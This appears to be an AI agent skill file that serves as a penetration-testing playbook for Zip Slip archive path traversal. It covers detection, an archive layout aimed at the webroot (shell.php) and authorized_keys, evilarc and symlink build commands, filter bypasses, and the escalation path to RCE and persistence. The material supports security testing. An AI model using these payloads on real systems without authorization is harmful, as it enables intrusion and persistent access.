---
name: zip-slip
description: "Zip Slip (archive extraction path traversal). Use when an app extracts an uploaded/processed archive (zip/tar/jar/war/apk/rar/7z) and may write entries outside the target dir."
metadata:
  user-invocable: "true"
---

# Zip Slip

## Shortcut
Craft an archive whose entry names contain `../` so extraction writes outside the intended directory, overwriting a file that grants code exec (webshell in webroot, cron, `authorized_keys`, a startup script). Build it with evilarc/slipit, upload, and check whether the planted file appears at the traversed path.

## Detection
- Upload an archive with an entry like `../../../../tmp/zipslip_poc` and check if the file lands outside the extraction dir.
- False positives: extractor that sanitizes/validates entry paths (rejects `..`) is safe. Confirm the file actually wrote to the traversed location.

## Payloads
Malicious archive layout:
```
evil.zip
 └── ../../../../var/www/html/shell.php
 └── ../../../../home/user/.ssh/authorized_keys
```
Build it:
```bash
python evilarc.py shell.php -o unix -f evil.zip -p var/www/html/ -d 10
# or symlink variant (extractor follows link on read/write):
ln -s ../../../index.php link.txt && zip --symlinks evil.zip link.txt
```

## Bypasses
- `../` filtered -> try `..\\` (Windows), absolute paths, or deep `....//` depending on the extractor's normalization.
- Symlink-following extractors: ship a symlink entry pointing outside the dir.

## Escalation & Impact
- Write to webroot -> RCE via dropped webshell; overwrite `authorized_keys`/cron/startup -> persistence/RCE as the service user.
- Demonstrate with a benign file written outside the extraction dir, then note the webshell/RCE chain (drop an actual shell only in scope).

## Tools
- [evilarc](https://github.com/ptoomey3/evilarc), [slipit](https://github.com/usdAG/slipit), [snyk/zip-slip-vulnerability](https://github.com/snyk/zip-slip-vulnerability) (affected libs).

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Zip%20Slip
- https://snyk.io/research/zip-slip-vulnerability
